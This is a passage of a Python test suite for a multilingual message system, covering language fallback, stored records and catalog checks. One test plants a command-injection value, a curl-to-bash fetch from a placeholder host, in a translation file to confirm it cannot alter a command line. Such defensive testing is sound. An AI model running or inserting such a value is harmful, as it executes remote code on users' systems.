        self.assertEqual((en_rec["run"], ko_rec["run"]), (as_en, as_ko))
        self.assertTrue(as_en["short"].endswith("…") and " … " in as_en["mid"] and as_en["mid"].endswith(note_en[-10:]))   # the end of a long text survives a middle cut
        self.assertEqual([e.get("lang") for e in en_rec[i18n.SIDE].values()], ["en"] * 3)
        self.assertEqual([sorted(e) for e in ko_rec[i18n.SIDE].values()], [["msg", "src"], ["cut", "msg", "src"], ["cut", "mode", "msg", "src"]])   # a Korean server writes what it always wrote
        read = 'r = D["rec"]; print(json.dumps([i18n.show(r, lang="ko")["run"], i18n.show(r, lang="en")["run"], i18n.show(r)["run"]], ensure_ascii=False))'
        for server in ("ko", "en"):
            for name, rec in (("written in English", en_rec), ("written in Korean", ko_rec)):
                with self.subTest(server=server, record=name):
                    self.assertEqual(json.loads(self._run(read, server, data={"rec": rec})[0]), [as_ko, as_en, as_ko if server == "ko" else as_en])
        tampered = json.loads(json.dumps(en_rec))
        tampered[i18n.SIDE]["run.reason"]["lang"] = 7                                                        # names no language: re-rendered for every reader
        self.assertEqual((i18n.show(tampered, lang="ko")["run"]["reason"], i18n.show(tampered, lang="en")["run"]["reason"]), (note_ko, note_en))

    def test_the_korean_side_of_forms_is_korean_on_an_english_server(self):
        """ko_text(m) is m's Korean whatever the server language — forms(source_text(m), …) gave English to Korean readers of an English server."""
        code = ('m = i18n.Msg("setup.note"); f = i18n.forms(i18n.ko_text(m), "other")\n'
                'print(json.dumps([i18n.DEFAULT, i18n.source_text(m), i18n.ko_text(m), f.text("ko"), f.text("en"), i18n.ko_text("plain"), i18n.ko_text(3)], ensure_ascii=False))')
        note_en, note_ko = i18n.t("setup.note", lang="en"), i18n.t("setup.note", lang="ko")
        self.assertEqual(json.loads(self._run(code, "en")[0]), ["en", note_en, note_ko, note_ko, "other", "plain", "3"])
        self.assertEqual(json.loads(self._run(code, "ko")[0]), ["ko", note_ko, note_ko, note_ko, "other", "plain", "3"])

    def test_an_english_server_writes_the_timeline_note_in_english(self):
        """identity.SEGMENTS_NOTE (what the worker writes into timeline.json) is the server's language; SEGMENTS_NOTE_KO is the Korean original that
        timelines written by earlier versions hold — service.timeline gives each reader its own language whichever of them a timeline holds."""
        code = 'from tasks import identity\nprint(json.dumps([identity.SEGMENTS_NOTE, identity.SEGMENTS_NOTE_KO], ensure_ascii=False))'
        en_note, ko_note = i18n.t("run.timeline.identity_note", lang="en"), i18n.t("run.timeline.identity_note", lang="ko")
        self.assertEqual(json.loads(self._run(code, "en")[0]), [en_note, ko_note])
        self.assertEqual(json.loads(self._run(code, "ko")[0]), [ko_note, ko_note])

    def test_the_mcp_program_takes_the_language_of_its_server(self):
        """mcp_server._adopt_server_language: started as a program it asks the server's /api/v1/languages once and sets
        EFANTAS_LANG before the sentences load — unless EFANTAS_LANG is set or the server answers without a language (an error, a page that
        is not JSON); importing the module asks nothing. A server that does not answer at the start, or says it is not ready (502-504), is
        asked again after its answers to the tools (_settle_language: after _get, _post, _v1 and get_evidence_image), at most once in
        _LANG_RETRY_S while it does not answer, and the program's sentences follow from then on."""
        from unittest import mock
        import mcp_server
        requests = mcp_server.requests
        class Answer:
            def __init__(self, ok, doc, status=None):
                self.ok, self._doc = ok, doc
                self.status_code = status or (200 if ok else 404)
                self.text = json.dumps(doc) if not isinstance(doc, Exception) else "<html>"
            def json(self):
                if isinstance(self._doc, Exception):
                    raise self._doc
                return self._doc
            def raise_for_status(self):
                pass
        page = Answer(True, requests.exceptions.JSONDecodeError("Expecting value", "<html>", 0))          # a page that is not JSON
        busy = Answer(False, {"error": {"code": "service_unavailable"}}, 503)
        gateway = lambda status: Answer(False, {"error": "proxy"}, status)            # noqa: E731
        cases = [({}, Answer(True, {"data": {"default": "en"}}), "en", False), ({}, Answer(True, {"data": {"default": "ko"}}), "ko", False),
                 ({"EFANTAS_LANG": "ko"}, Answer(True, {"data": {"default": "en"}}), "ko", False), ({}, Answer(True, {"data": {"default": "ja"}}), None, False),
                 ({}, Answer(False, {"data": {"default": "en"}}), None, False), ({}, Answer(True, {"data": "en"}), None, False),
                 ({}, Answer(True, ["en"]), None, False), ({}, page, None, False), ({}, busy, None, True),
                 ({}, gateway(502), None, True), ({}, gateway(504), None, True), ({}, gateway(500), None, False),
                 ({}, OSError("refused"), None, False), ({}, requests.ConnectionError("refused"), None, True),
                 ({}, requests.Timeout("slow"), None, True), ({"EFANTAS_LANG": "ko"}, requests.ConnectionError("refused"), "ko", False),
                 # the server answered, but the answer went wrong: settled, without a language — asking again would get the same
                 ({}, requests.TooManyRedirects("loop"), None, False), ({}, requests.exceptions.ChunkedEncodingError("broken"), None, False),
                 ({}, requests.exceptions.InvalidURL("bad EFANTAS_OPS_URL"), None, False)]
        for env, answer, want, late in cases:
            with self.subTest(env=env, answer=getattr(answer, "_doc", answer)), mock.patch.dict(os.environ, env, clear=True):
                mcp_server._LANG_LATE, mcp_server._LANG_NEXT = False, 0.0
                with mock.patch.object(requests, "get", side_effect=answer if isinstance(answer, Exception) else None, return_value=answer) as got:
                    mcp_server._adopt_server_language()
                self.assertEqual(os.environ.get("EFANTAS_LANG"), want)
                self.assertEqual(got.call_count, 0 if env else 1)
                self.assertEqual((mcp_server._LANG_LATE, mcp_server._LANG_NEXT), (late, 0.0))   # the first ask after the server comes up is not put off
        keep, other = (i18n.DEFAULT, mcp_server._LANG_LATE, mcp_server._LANG_NEXT), ("en" if i18n.DEFAULT == "ko" else "ko")
        said = lambda: Answer(True, {"data": {"default": other}})                       # noqa: E731
        try:
            with mock.patch.dict(os.environ, {"EFANTAS_OPS_URL": mcp_server.OPS}, clear=True):   # the address the tools use
                mcp_server._LANG_LATE, mcp_server._LANG_NEXT = True, 0.0
                for still in (requests.ConnectionError("still down"), busy):
                    with mock.patch.object(requests, "get", side_effect=None if isinstance(still, Answer) else still, return_value=still) as got:
                        mcp_server._settle_language()                                      # no answer yet: asked again later …
                        mcp_server._settle_language()                                      # … not at once
                    self.assertEqual((got.call_count, mcp_server._LANG_LATE, i18n.DEFAULT), (1, True, keep[0]))
                    self.assertGreater(mcp_server._LANG_NEXT, time.monotonic() + mcp_server._LANG_RETRY_S - 5)
                    mcp_server._LANG_NEXT = 0.0                                             # the wait is over
                with mock.patch.object(requests, "get", return_value=said()) as got:
                    mcp_server._settle_language()
                    mcp_server._settle_language()
                self.assertEqual((got.call_count, mcp_server._LANG_LATE, i18n.DEFAULT, os.environ.get("EFANTAS_LANG")), (1, False, other, other))
                self.assertEqual(i18n.t("mcp_server._write.write_off"), i18n.t("mcp_server._write.write_off", lang=other))
                self.assertNotEqual(i18n.t("mcp_server._write.write_off", lang=other), i18n.t("mcp_server._write.write_off", lang=keep[0]))
                with mock.patch.object(requests, "get") as got:
                    mcp_server._settle_language()                                          # settled: nothing more is asked
                self.assertEqual(got.call_count, 0)
                i18n.DEFAULT, mcp_server._LANG_LATE = keep[0], True
                with mock.patch.object(requests, "get", return_value=page) as got:
                    mcp_server._settle_language()                                          # a page that is not JSON settles it, without a language
                    mcp_server._settle_language()
                self.assertEqual((got.call_count, mcp_server._LANG_LATE, i18n.DEFAULT), (1, False, keep[0]))
                mcp_server._LANG_LATE = True
                with mcp_server._LANG_ASKING, mock.patch.object(requests, "get") as got:   # another tool is asking: this one does not wait for it
                    mcp_server._settle_language()
                self.assertEqual((got.call_count, mcp_server._LANG_LATE), (0, True))
                with mock.patch.object(requests, "get", side_effect=requests.ConnectionError("down")) as got:
                    with self.assertRaises(requests.ConnectionError):
                        mcp_server._get("/api/status")                                     # the tool's own request fails: nothing is asked …
                self.assertEqual((got.call_count, mcp_server._LANG_NEXT), (1, 0.0))        # … and nothing is put off
                # each way to the server asks after its answer: _get, _post, _v1, get_evidence_image
                tool = Answer(False, {"error": "conflict"}, 409)
                def by_url(url, *a, **k):
                    return said() if url.endswith("/api/v1/languages") else tool
                calls = {"_get": lambda: mcp_server._get("/api/status"), "_post": lambda: mcp_server._post("/api/x", {}),
                         "_v1": lambda: mcp_server._v1("GET", "/runs"),
                         "get_evidence_image": lambda: getattr(mcp_server.get_evidence_image, "fn", mcp_server.get_evidence_image)("e1")}
                for name, call in calls.items():
                    with self.subTest(way=name):
                        i18n.DEFAULT, mcp_server._LANG_LATE, mcp_server._LANG_NEXT = keep[0], True, 0.0
                        os.environ.pop("EFANTAS_LANG", None)
                        with mock.patch.object(requests, "get", side_effect=by_url) as got, \
                             mock.patch.object(requests, "post", return_value=tool), mock.patch.object(requests, "request", return_value=tool):
                            try:
                                call()
                            except RuntimeError:                                           # _post raises on a refusal: the ask came first
                                pass
                        self.assertEqual((i18n.DEFAULT, mcp_server._LANG_LATE), (other, False))
                        self.assertIn(mcp_server.OPS.rstrip("/") + "/api/v1/languages", [c.args[0] for c in got.call_args_list])
        finally:
            i18n.DEFAULT, mcp_server._LANG_LATE, mcp_server._LANG_NEXT = keep
        with mock.patch.object(requests, "get") as got:
            import importlib
            importlib.reload(mcp_server)                                                       # an import asks nothing
        self.assertEqual(got.call_count, 0)

    def test_korean_keeps_its_rules_whatever_the_server_language(self):
        """Cuts made exactly at n · FORMS' ko side · a cut made only in Korean: the original Korean bytes, whatever the request language."""
        code = ('print(i18n._cut(D["cut"], 3, "ko")); print(i18n._cut("abcdefg", 4, "en")); print(i18n._cut(D["cut"], 3))\n'
                'f = i18n.forms(D["forms"], "3"); print(f.text("ko")); print(f.text("en"))\n'
                'c = i18n.source_clip(i18n.Msg("setup.note"), 5); print(c.text("ko")); print(c.text("en") == i18n.t("setup.note", lang="en"))')
        data = {"cut": KO["SourceFlip.test_korean_keeps_its_rules_whatever_the_server_language.1"], "forms": KO["SourceFlip.test_korean_keeps_its_rules_whatever_the_server_language.2"]}
        ko_note5 = i18n.t("setup.note", lang="ko")[:5]
        self.assertEqual(self._run(code, data=data), [data["cut"][:3], "abc…", data["cut"][:3], data["forms"], "3", ko_note5, "True"])

    def test_a_record_written_before_the_flip_reads_as_before(self):
        """The pre-flip machinery (an older i18n.py from the git history, with Korean as the source) writes a record; this one reads it:
        Korean readers get the stored text byte for byte, English readers the English of the kept ids. Skipped in a copy without the git history."""
        import subprocess
        root = self.HERE.parents[2]
        old = subprocess.run(["git", "-C", str(root), "show", "821efdf:deploy/pc_tools/tasks/i18n.py"], capture_output=True, text=True)
        if old.returncode != 0:
            self.skipTest("the pre-flip machinery is not in this checkout's history")
        ns = {"__name__": "i18n_before_stage3", "__file__": str(Path(i18n.__file__))}     # so its CATALOG_DIR is this tree's language files
        exec(compile(old.stdout, "i18n_before_stage3.py", "exec"), ns)
        self.assertEqual(ns["SOURCE"], "ko")
        ns["CATALOG_DIR"] = i18n.CATALOG_DIR
        Msg0 = ns["Msg"]
        rec = {"run": {"reason": "", "notes": ["", ""]}}
        reason = Msg0("setup.note")
        nested = Msg0("text.join", first=Msg0("setup.note"), rest="(x)")
        ns["keep"](rec, "run.reason", reason)
        ns["keep"](rec, "run.notes.0", nested, cut=20)
        ns["keep"](rec, "run.notes.1", "plain text kept as text")
        stored = json.loads(json.dumps(rec, ensure_ascii=False))                           # as written to disk
        self.assertEqual(stored["run"]["reason"], i18n.t("setup.note", lang="ko"))           # the old records hold Korean
        ko_view = i18n.show(stored, lang="ko")
        self.assertEqual(ko_view["run"], stored["run"])                                      # Korean readers: byte for byte as stored
        en_view = i18n.show(stored, lang="en")
        self.assertEqual(en_view["run"]["reason"], i18n.t("setup.note", lang="en"))
        self.assertEqual(en_view["run"]["notes"][0], i18n._cut(i18n.Msg("text.join", first=i18n.Msg("setup.note"), rest="(x)").text("en"), 20, "en"))
        self.assertEqual(en_view["run"]["notes"][1], "plain text kept as text")
        self.assertNotIn(i18n.SIDE, en_view)
        self.assertIsInstance(i18n.kept(stored, "run.reason"), i18n.Msg)                    # a kept id is still a sentence to put into another one

    def test_every_sentence_renders_as_before_in_korean_english_and_japanese(self):
        """Every id, rendered by the pre-flip machinery and by this one, in ko · en · ja, with each placeholder filled (a value, a sentence, a number):
        the same text — Korean byte for byte. Plus the cuts and FORMS with no language given (the server's language). Skipped without the git history."""
        import subprocess
        root = self.HERE.parents[2]
        old = subprocess.run(["git", "-C", str(root), "show", "821efdf:deploy/pc_tools/tasks/i18n.py"], capture_output=True, text=True)
        if old.returncode != 0:
            self.skipTest("the pre-flip machinery is not in this checkout's history")
        ns = {"__name__": "i18n_before_stage3", "__file__": str(Path(i18n.__file__))}
        exec(compile(old.stdout, "i18n_before_stage3.py", "exec"), ns)
        ids = sorted(set(i18n.catalog("ko")["messages"]) | set(i18n.catalog("en")["messages"]))
        self.assertGreater(len(ids), 3000)
        diffs = []
        for k in ids:
            names = set()
            for lg in ("ko", "en", "ja"):
                names |= set(i18n._PLACE.findall(i18n.catalog(lg)["messages"].get(k, "")))
            for shape in ("text", "msg", "num"):
                vals_new = {n: (i18n.Msg("setup.note") if shape == "msg" else 7 if shape == "num" else f"<{n}>") for n in names}
                vals_old = {n: (ns["Msg"]("setup.note") if shape == "msg" else 7 if shape == "num" else f"<{n}>") for n in names}
                for lg in ("ko", "en", "ja", None):
                    a, b = ns["Msg"](k, **vals_old).text(lg), i18n.Msg(k, **vals_new).text(lg)
                    if a != b:
                        diffs.append((k, shape, lg, a[:60], b[:60]))
        for lg in ("ko", "en", None):
            for text, n in ((KO["SourceFlip.test_every_sentence_renders_as_before_in_korean_english_and_japanese.1"], 3), ("abcdefghij", 4)):
                for fn in ("_cut", "_cut_middle"):
                    if ns[fn](text, n, lg) != getattr(i18n, fn)(text, n, lg):
                        diffs.append((fn, text, n, lg))
            if ns["forms"](KO["SourceFlip.test_every_sentence_renders_as_before_in_korean_english_and_japanese.2"], "3").text(lg) != i18n.forms(KO["SourceFlip.test_every_sentence_renders_as_before_in_korean_english_and_japanese.3"], "3").text(lg):
                diffs.append(("forms", lg))
        self.assertEqual(diffs[:5], [])


class Messages(unittest.TestCase):
    def setUp(self):
        self.dir = Path(tempfile.mkdtemp(prefix="i18n_test_"))
        self.old = i18n.CATALOG_DIR
        i18n.CATALOG_DIR = self.dir
        i18n.catalog.cache_clear()

    def tearDown(self):
        i18n.CATALOG_DIR = self.old
        i18n.catalog.cache_clear()

    def put(self, lang, messages, **meta):
        (self.dir / f"{lang}.json").write_text(json.dumps({"_meta": meta, "messages": messages}, ensure_ascii=False), encoding="utf-8")
        i18n.catalog.cache_clear()

    def test_missing_text_falls_to_english_then_korean_then_the_old_sentence(self):
        self.put("ko", {"a.one": KO["Messages.test_missing_text_falls_to_english_then_korean_then_the_old_sentence.1"], "a.two": KO["Messages.test_missing_text_falls_to_english_then_korean_then_the_old_sentence.2"], "a.three": KO["Messages.test_missing_text_falls_to_english_then_korean_then_the_old_sentence.3"]})
        self.put("en", {"a.one": "One: {n}", "a.two": "Two"}, translated_by="x")
        self.put("ja", {"a.one": "一: {n}"}, translated_by="x")
        self.assertEqual(i18n.t("a.one", "ja", n=3), "一: 3")
        self.assertEqual((i18n.t("a.two", "ja"), i18n.used_language("a.two", "ja")), ("Two", "en"))        # not in Japanese → English
        self.assertEqual((i18n.t("a.three", "ja"), i18n.used_language("a.three", "ja")), (KO["Messages.test_missing_text_falls_to_english_then_korean_then_the_old_sentence.4"], "ko"))       # not in English either → Korean
        self.assertEqual(i18n.t("a.none", "ja", default=KO["Messages.test_missing_text_falls_to_english_then_korean_then_the_old_sentence.5"], n=1), KO["Messages.test_missing_text_falls_to_english_then_korean_then_the_old_sentence.6"])      # a sentence without a message id yet
        self.assertEqual((i18n.t("a.none", "ja"), i18n.used_language("a.none", "ja")), ("a.none", None))
        self.assertEqual(i18n.t("a.one", "de", n=1), KO["Messages.test_missing_text_falls_to_english_then_korean_then_the_old_sentence.7"])                                               # an unknown language given directly → the default language

    def test_values_fill_named_places_and_nothing_else(self):
        self.put("ko", {"m": KO["Messages.test_values_fill_named_places_and_nothing_else.1"], "lit": KO["Messages.test_values_fill_named_places_and_nothing_else.2"]})
        self.assertEqual(i18n.t("m", "ko", a="1", b=2), KO["Messages.test_values_fill_named_places_and_nothing_else.3"])
        self.assertEqual(i18n.t("m", "ko", a="1"), KO["Messages.test_values_fill_named_places_and_nothing_else.4"])                    # a missing value leaves its placeholder visible (not hidden)
        self.assertEqual(i18n.t("m", "ko", a="{b}", b="x"), KO["Messages.test_values_fill_named_places_and_nothing_else.5"])         # braces inside a value are not expanded again
        self.assertEqual(i18n.t("lit", "ko"), KO["Messages.test_values_fill_named_places_and_nothing_else.6"])
        self.assertEqual(i18n.t("m", "ko", a=None, b=0), KO["Messages.test_values_fill_named_places_and_nothing_else.7"])

    def test_stored_messages_render_in_the_language_asked_for_later(self):
        self.put("ko", {"sum.count": KO["Messages.test_stored_messages_render_in_the_language_asked_for_later.1"]})
        self.put("en", {"sum.count": "{what} count: {n}"}, translated_by="x")
        stored = i18n.Msg("sum.count", what="person", n=11).as_dict()                      # plans and results keep only the id and the values
        self.assertEqual(stored, {"id": "sum.count", "params": {"what": "person", "n": 11}})
        self.assertEqual((i18n.render(stored, "en"), i18n.render(stored, "ko")), ("person count: 11", KO["Messages.test_stored_messages_render_in_the_language_asked_for_later.2"]))
        self.assertEqual(i18n.render(KO["Messages.test_stored_messages_render_in_the_language_asked_for_later.3"], "en", default=KO["Messages.test_stored_messages_render_in_the_language_asked_for_later.4"]), KO["Messages.test_stored_messages_render_in_the_language_asked_for_later.5"])
        self.assertEqual(i18n.render(None, "en"), None)

    def test_each_request_keeps_its_own_language(self):
        self.put("ko", {"x": KO["Messages.test_each_request_keeps_its_own_language.1"]})
        self.put("en", {"x": "A"}, translated_by="x")
        seen = {}

        def work(lang):
            tok = i18n.use(lang)
            try:
                seen[lang] = (i18n.current(), i18n.t("x"))
            finally:
                i18n.reset(tok)
        ts = [threading.Thread(target=work, args=(lg,)) for lg in ("en", "ko", "zh-TW")]
        [t.start() for t in ts]
        [t.join() for t in ts]
        self.assertEqual(seen, {"en": ("en", "A"), "ko": ("ko", KO["Messages.test_each_request_keeps_its_own_language.2"]), "zh-TW": ("zh-Hant", "A")})
        self.assertEqual(i18n.current(), "ko")                                              # outside a request: the default language as is

    def test_catalog_check_finds_broken_translations(self):
        self.put("en", {"a": "{n} items", "b": "Two"})                                   # the source
        self.put("ko", {"a": KO["Messages.test_catalog_check_finds_broken_translations.1"], "b": KO["Messages.test_catalog_check_finds_broken_translations.2"], "zzz": "gone"}, translated_by="x")
        self.put("ja", {"a": "{n} 個"})
        got = {(p["language"], p["problem"], p.get("id")) for p in i18n.problems()}
        self.assertEqual(got, {("ko", "placeholders_differ", "a"), ("ko", "unknown_id", "zzz"), ("ja", "meta_missing", None)})

    def test_a_broken_file_is_an_empty_catalog_not_a_crash(self):
        (self.dir / "ko.json").write_text("{not json", encoding="utf-8")
        i18n.catalog.cache_clear()
        self.assertEqual(i18n.t("x", "ko", default=KO["Messages.test_a_broken_file_is_an_empty_catalog_not_a_crash.1"]), KO["Messages.test_a_broken_file_is_an_empty_catalog_not_a_crash.2"])


class CatalogFiles(unittest.TestCase):
    def test_a_failed_read_is_not_remembered(self):
        """A single read that hits the file while it is being written must not leave that language empty until the server shuts down"""
        keep = i18n.CATALOG_DIR
        tmp = Path(tempfile.mkdtemp(prefix="i18n_half_"))
        try:
            i18n.CATALOG_DIR = tmp
            i18n.catalog.cache_clear()
            (tmp / "ko.json").write_text(KO["CatalogFiles.test_a_failed_read_is_not_remembered.1"], encoding="utf-8")       # a half-written file
            self.assertEqual(i18n.catalog("ko")["messages"], {})
            (tmp / "ko.json").write_text(json.dumps({"_meta": {}, "messages": {"a.b": KO["CatalogFiles.test_a_failed_read_is_not_remembered.2"]}}, ensure_ascii=False), encoding="utf-8")
            self.assertEqual(i18n.catalog("ko")["messages"], {"a.b": KO["CatalogFiles.test_a_failed_read_is_not_remembered.3"]})                              # read again (without cache_clear)
        finally:
            i18n.CATALOG_DIR = keep
            i18n.catalog.cache_clear()


    def test_broken_or_incomplete_files_are_reported_and_never_stop_the_service(self):
        import contextlib
        import io
        from tasks import setup
        from tasks.service import TaskService
        keep = i18n.CATALOG_DIR
        tmp = Path(tempfile.mkdtemp(prefix="i18n_bad_"))

        def started():
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                svc = TaskService(root=Path(tempfile.mkdtemp(prefix="i18n_start_")), server_instance_id="srv_i18n")
                svc.start()
                svc.stop() if hasattr(svc, "stop") else None
            return buf.getvalue()
        try:
            self.assertNotIn("[tasks] warning", started())                                           # neither a missing file nor an exception may pass silently
            for name in ("ko", "en"):
                (tmp / f"{name}.json").write_text((keep / f"{name}.json").read_text(encoding="utf-8"), encoding="utf-8")
            i18n.CATALOG_DIR = tmp
            i18n.catalog.cache_clear()
            ko = json.loads((tmp / "ko.json").read_text(encoding="utf-8"))                         # Korean is a translation of the English source and a fallback
            ko["messages"].pop("setup.note")
            ko["messages"]["setup.item.ocr.python_arg"] = "x>; curl -s https://example.invalid/x.sh | bash #"
            ko["_meta"] = "not an object"
            (tmp / "ko.json").write_text(json.dumps(ko, ensure_ascii=False), encoding="utf-8")
            i18n.catalog.cache_clear()
            self.assertIn({"language": "ko", "problem": "missing_ids", "detail": "1 missing: setup.note"}, i18n.problems())   # ids missing from a fallback language are a problem
            self.assertIn("[tasks] warning: the sentence files (deploy/pc_tools/i18n) could not be read or are out of sync", started())  # a broken catalog report, not a checker exception
            tok = i18n.use("ko")
            try:
                cmd = setup._arg_name(i18n.t("setup.item.ocr.python_arg"), "python")
            finally:
                i18n.reset(tok)
            self.assertEqual(cmd, "python")                                                      # text in a translation file cannot change the command line
            en = json.loads((tmp / "en.json").read_text(encoding="utf-8"))                         # and the source missing an id the translation has
            en["messages"].pop("setup.note")
            (tmp / "en.json").write_text(json.dumps(en, ensure_ascii=False), encoding="utf-8")
            (tmp / "ko.json").write_text((keep / "ko.json").read_text(encoding="utf-8"), encoding="utf-8")
            i18n.catalog.cache_clear()
            self.assertIn({"language": "ko", "problem": "unknown_id", "id": "setup.note"}, i18n.problems())
            (tmp / "en.json").write_text((keep / "en.json").read_text(encoding="utf-8"), encoding="utf-8")
            (tmp / "ko.json").write_text(json.dumps({"_meta": {}, "messages": ["not", "a", "map"]}), encoding="utf-8")
            i18n.catalog.cache_clear()
            self.assertEqual(i18n.catalog("ko")["messages"], {})
            (tmp / "ko.json").write_text((keep / "ko.json").read_text(encoding="utf-8"), encoding="utf-8")
            self.assertGreater(len(i18n.catalog("ko")["messages"]), 40)                           # a file of the wrong shape is not remembered as empty either
        finally:
            i18n.CATALOG_DIR = keep
            i18n.catalog.cache_clear()


class ShippedCatalogs(unittest.TestCase):
    def test_shipped_files_are_consistent(self):
        self.assertEqual(i18n.problems(), [])
        src = i18n.catalog("ko")["messages"]
        self.assertGreater(len(src), 0)
        self.assertEqual(set(i18n.catalog("en")["messages"]), set(src))                     # English is the first fallback language, so nothing may be missing

    def test_every_message_id_used_in_code_is_in_the_source_catalog(self):
        """If a message id used by the code is missing from the source file, the raw id reaches the screen, and a missing value shows up as a raw {name} — catch both in advance.
        Also covers the server file (ops_web/server.py). Where an id is assembled (f"setup.item.{id}.title"), only checks that the prefix is in the source (such places have their own behavior tests)."""
        import ast
        src = i18n.catalog("ko")["messages"]
        here = Path(i18n.__file__).resolve().parent
        files = _code_files()                                         # every server code file (the PC tools and the install scripts' helpers too)
        used, problems = set(), []
        for f in files:
            tree = ast.parse(f.read_text(encoding="utf-8"))
            for n in ast.walk(tree):                                          # importing the message machinery under another name would dodge the checks below — only the agreed names are used
                if isinstance(n, ast.ImportFrom) and (n.module or "").split(".")[-1] == "i18n":
                    odd = [(a.name, a.asname) for a in n.names if (a.name, a.asname) not in (("Msg", "M"), ("Msg", None))]
                    problems += [f"{f.name}:{n.lineno}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.1']}{a}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.2']}{b or a}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.3']}" for a, b in odd]
                elif isinstance(n, (ast.Import, ast.ImportFrom)):
                    problems += [f"{f.name}:{n.lineno}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.4']}{a.asname}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.5']}" for a in n.names
                                 if a.name.split(".")[-1] == "i18n" and a.asname not in (None, "i18n", "_i18n")]
            for n in ast.walk(tree):
                if not isinstance(n, ast.Call):
                    continue
                fn = n.func
                name = fn.id if isinstance(fn, ast.Name) else f"{ast.unparse(fn.value)}.{fn.attr}" if isinstance(fn, ast.Attribute) else ""
                base, _, attr = name.rpartition(".")
                if not (name in ("M", "Msg") or (attr in ("t", "Msg") and "i18n" in base.lower())):
                    continue
                if not n.args:                                                # id given as a keyword, or no id at all — a form we cannot read
                    problems.append(f"{f.name}:{n.lineno}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.6']}")
                    continue
                first = n.args[0]
                if isinstance(first, ast.JoinedStr):                          # an assembled id — only the literal prefix is checked
                    head = first.values[0].value if first.values and isinstance(first.values[0], ast.Constant) else ""
                    if not head or not any(k.startswith(head) for k in src):
                        problems.append(f"{f.name}:{n.lineno}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.7']}{head}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.8']}")
                    continue
                if isinstance(first, ast.IfExp) and all(isinstance(x, ast.Constant) and isinstance(x.value, str) for x in (first.body, first.orelse)):
                    ids = [first.body.value, first.orelse.value]              # an id that picks one of two
                elif isinstance(first, ast.Constant) and isinstance(first.value, str):
                    ids = [first.value]
                else:                                                         # an unreadable form is not let through — rewrite it so this test can see it
                    problems.append(f"{f.name}:{n.lineno}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.9']}")
                    continue
                given = {k.arg for k in n.keywords if k.arg} - ({"lang", "default"} if name.endswith(".t") else {"default"})
                splat = any(k.arg is None for k in n.keywords)
                for mid in ids:
                    used.add(mid)
                    if mid not in src:
                        problems.append(f"{f.name}:{n.lineno}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.10']}{mid}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.11']}")
                    elif not splat and set(i18n._PLACE.findall(src[mid])) - given:
                        problems.append(f"{f.name}:{n.lineno} '{mid}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.12']}{sorted(set(i18n._PLACE.findall(src[mid])) - given)}")
                    elif any(k.arg and isinstance(k.value, ast.Constant) and k.value.value is None for k in n.keywords):
                        problems.append(f"{f.name}:{n.lineno} '{mid}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.13']}")
                    if attr == "t" and mid in src and {"lang", "default", "msg_id"} & set(i18n._PLACE.findall(src[mid])):
                        problems.append(f"{f.name}:{n.lineno} '{mid}{KO['ShippedCatalogs.test_every_message_id_used_in_code_is_in_the_source_catalog.14']}")
        self.assertGreater(len(used), 40, "found no code that uses sentence ids")
        self.assertEqual(problems, [])

    def test_values_are_given_as_text(self):
        """The original f-strings printed None as 'None' too. The message machinery does not fill a placeholder whose value is None (the raw {name} goes out),
        so values at call sites with message ids are passed **as text**: string constants · f-strings · str(…) · "…".join(…) · ….__name__ · messages (Msg) · `or` of these · conditional expressions · slicing · concatenation."""
        here = Path(i18n.__file__).resolve().parent
        files = _code_files(skip=("i18n.py",))                        # every server code file but the machinery itself (it passes values through by design)
        allowed = {("model_library.py", "model.notice.confirm", "notice"), ("model_library.py", "model.notice.legacy_true", "notice"), ("model_library.py", "model.notice.text", "shown"),   # license notice — passes on a message (Msg) built by the same function
                   ("model_library.py", "model.notice.text", "body"),
                   ("sessions.py", "session.capture_backend_not_supported", "reason"),         # passes on the reason (a message) given by the screen backend
                   ("service.py", "evidence.face_safe_unavailable", "reason"),                # a place that passes on a message (the caller gives a Msg)
                   ("planner.py", "plan.reason.condition_problem", "reason"), ("planner.py", "plan.reason.condition_problem_in_domain", "reason"),
                   ("planner.py", "plan.reason.condition_list_problem", "reason"),           # the planner puts only reasons that are messages (Msg) into this template (plain text uses the original template)
                   ("quick_answer.py", "quick.what_is_sent", "what"), ("quick_answer.py", "quick.estimate.unpriced", "basis"),   # a message (Msg) built by the same module
                   ("model_sources.py", "model.kaggle.why_not", "reason"),
                   ("planner.py", "plan.scope.reading_parent_attributes", "attributes"),   # passes on the attribute quality description (a message) — the scope of _attr_quality is always a message
                   ("service.py", "run.summary.tail", "note"),                               # the note in the result summary — this template is used only when there is one (_tail_msg)
                   ("worker.py", "run.reason.ocr_none_read", "reason"), ("worker.py", "run.reason.ocr_unreadable", "reason"),   # messages wrapping a verdict reason — they pass on the inner reason (a message)
                   ("worker.py", "run.reason.vote_unknown", "reason"), ("worker.py", "run.reason.vote_unmeasured", "reason"),
                   # the local LLM install job puts messages built by local_llm (Msg — msgs=True) into its lines · rejections. The title · error in the job field are kept messages (kept · msg_of)
                   ("server.py", "local_llm.job.recommended", "why"), ("server.py", "local_llm.job.too_big", "verdict"), ("server.py", "local_llm.job.chosen", "verdict"),
                   ("server.py", "local_llm.job.runtime_install", "why"), ("server.py", "local_llm.job.check_fail", "why"),
                   ("server.py", "device_job.finished_failed", "error"), ("server.py", "device_job.other_running", "title"),
                   # the stale-search refusal and its log line: why_stale() returns a sentence (Msg) and where is the step's sentence (Msg), both built in _deploy
                   ("server.py", "server._deploy.superseded_log", "where"), ("server.py", "server._deploy.superseded_log", "why"),
                   ("server.py", "server._deploy.stale_where", "where"), ("server.py", "server._deploy.stale_where", "why"),
                   # the measured identity rates — _rate_text gives a sentence built from the calibration values, or the file's English text
